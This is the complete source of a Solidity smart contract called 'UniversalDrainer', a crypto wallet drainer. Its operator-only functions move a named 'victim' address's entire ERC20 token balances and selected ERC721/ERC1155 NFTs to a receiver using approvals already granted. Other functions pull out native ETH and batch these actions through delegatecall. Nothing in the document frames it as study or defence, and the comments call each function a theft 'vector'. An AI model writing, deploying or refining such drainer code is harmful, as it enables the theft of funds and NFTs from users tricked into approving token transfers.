// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface IERC20 {
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IERC721 {
    function safeTransferFrom(address from, address to, uint256 tokenId) external;
}

interface IERC1155 {
    function safeTransferFrom(address from, address to, uint256 id, uint256 amount, bytes calldata data) external;
}

contract UniversalDrainer {
    address public immutable operator;
    event Executed(address indexed victim, uint256 status);

    constructor() {
        operator = msg.sender;
    }

    modifier onlyOwner() {
        require(msg.sender == operator, "!");
        _;
    }

    // Legacy Vector: ERC20/NFT Standard Transfer
    function sweepTokens(address[] calldata tokens, address victim, address receiver) external onlyOwner {
        for (uint256 i = 0; i < tokens.length; i++) {
            uint256 bal = IERC20(tokens[i]).balanceOf(victim);
            if (bal > 0) {
                IERC20(tokens[i]).transferFrom(victim, receiver, bal);
            }
        }
    }

    // NFT Vector: Sweep multiple NFTs (721/1155)
    function sweepNFTs(address nftContract, uint256[] calldata ids, address victim, address receiver, bool is1155) external onlyOwner {
        for (uint256 i = 0; i < ids.length; i++) {
            if (is1155) {
                IERC1155(nftContract).safeTransferFrom(victim, receiver, ids[i], 1, "");
            } else {
                IERC721(nftContract).safeTransferFrom(victim, receiver, ids[i]);
            }
        }
    }

    // Native Vector: Extract ETH/Gas
    function sweepNative(address receiver) external onlyOwner {
    uint256 balance = address(this).balance;
    (bool sent, ) = payable(receiver).call{value: balance}("");
    require(sent, "ETH transfer failed");
    }

    // Multi-action Batching
    function multicall(bytes[] calldata data) external onlyOwner {
        for (uint256 i = 0; i < data.length; i++) {
            (bool success, ) = address(this).delegatecall(data[i]);
            require(success, "Sub-call failed");
        }
    }

    receive() external payable {}
}
